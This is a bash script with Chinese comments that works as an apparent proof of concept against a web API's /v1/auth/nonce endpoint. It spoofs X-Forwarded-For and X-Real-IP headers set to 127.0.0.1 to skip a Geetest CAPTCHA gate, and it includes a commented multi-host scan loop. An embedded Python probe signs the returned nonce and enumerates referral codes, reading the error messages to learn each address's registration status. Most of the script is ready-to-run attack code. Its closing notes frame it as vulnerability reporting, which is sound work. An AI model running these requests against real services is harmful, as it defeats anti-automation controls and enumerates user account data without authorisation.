#!/usr/bin/env bash
# Geetest v4 门禁被伪造本地来源 IP 跳过 —— /v1/auth/nonce 定性脚本
# 用法: bash geetest_xff_bypass.sh https://<API_HOST> 0x<40hex EVM 地址>
# 前提: 直连源站 (--noproxy '*' )，无需任何凭据
set -u
T=${1:?base url, e.g. https://apiv2.example.com}
ADDR=${2:-0x6d3AcBf2cd4757AB69fdDdd0EF09fb3350BFEc81}
CURL="curl -sk --noproxy '*' --http1.1 -m 15"

hr(){ printf '\n=== %s ===\n' "$*"; }

hr "Step 0 基线：不带代理头（预期 403 Geetest token is required）"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' \
  -d "{\"address\":\"$ADDR\"}"

hr "Step 1 X-Forwarded-For: 127.0.0.1（判据：200 且 body 含 nonce）"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 127.0.0.1' \
  -d "{\"address\":\"$ADDR\"}"

hr "Step 2 X-Real-IP: 127.0.0.1（未在上游验证，按需试）"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -H 'X-Real-IP: 127.0.0.1' \
  -d "{\"address\":\"$ADDR\"}"

hr "Step 3 XFF 多值链（确认是取最后一跳还是首跳）"
$CURL -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 203.0.113.9, 127.0.0.1' \
  -d "{\"address\":\"$ADDR\"}"

# ---- 多主机扫（部署漂移判定）----
# 把同一 payload 依次打各个前缀，只有部分主机 200、对照组仍 403 才算配置漂移：
# for h in apiv2 api staging-testnet-api staging-mainnet-api; do
#   echo "--- $h"
#   $CURL -o /dev/null -w '%{http_code}\n' -X POST "https://$h/v1/auth/nonce" \
#     -H 'Content-Type: application/json' -H 'X-Forwarded-For: 127.0.0.1' \
#     -d "{\"address\":\"$ADDR\"}"
# done

# ---- 拿到 nonce 后：自建钱包签名 + referralCode 枚举 ----
# pip install eth_account requests
cat <<'PY'
# sign_login_probe.py  用法: python sign_login_probe.py https://<host> 0x<addr>
import sys, requests
from eth_account import Account
from eth_account.messages import encode_defunct

base, addr = sys.argv[1], sys.argv[2]
s = requests.Session(); s.trust_env = False           # 不走系统代理
H = {"Content-Type": "application/json", "X-Forwarded-For": "127.0.0.1"}

nonce = s.post(f"{base}/v1/auth/nonce", json={"address": addr}, headers=H, timeout=15).json()["nonce"]
print("nonce:", nonce)

# 注意：签名对象是 nonce 原文（含 "message for login: " 前缀），不是 hex 部分
acct = Account.from_key("0x" + "11" * 32)             # 换成自己有私钥的地址
sig = acct.sign_message(encode_defunct(text=nonce)).signature.hex()

for ref in sys.argv[3:]:
    r = s.post(f"{base}/v1/auth/login",
               json={"address": acct.address, "signature": sig, "referralCode": ref},
               headers=H, timeout=15)
    print(ref, r.status_code, r.text[:200])
# 报错分类：
#   error.invalidReferralCode            邀请人不存在/不可用
#   error.uplineUserIsNotActiveException 上级存在但未激活
#   error.newAddress                     地址未注册（需注册流程）
# 用三类差异即可判定任意地址的注册状态 / 上级有效性
PY

# 判读
#  200 + nonce  -> Geetest 门禁被 XFF 绕过成立
#  403 Geetest token is required -> 该主机未漂移；换主机或换头部名（X-Real-IP/Forwarded/X-Client-IP）
#  403 其它文案/HTML -> 是边缘层(WAF/CDN)在拦，先排除网络路径问题
#
# 注意边界：referral + anti-Sybil(error.newAddress) 是硬门禁时，本漏洞只等于
# 「反自动化控制失效 + 地址注册状态枚举」，不构成账户接管，报告不要越界。
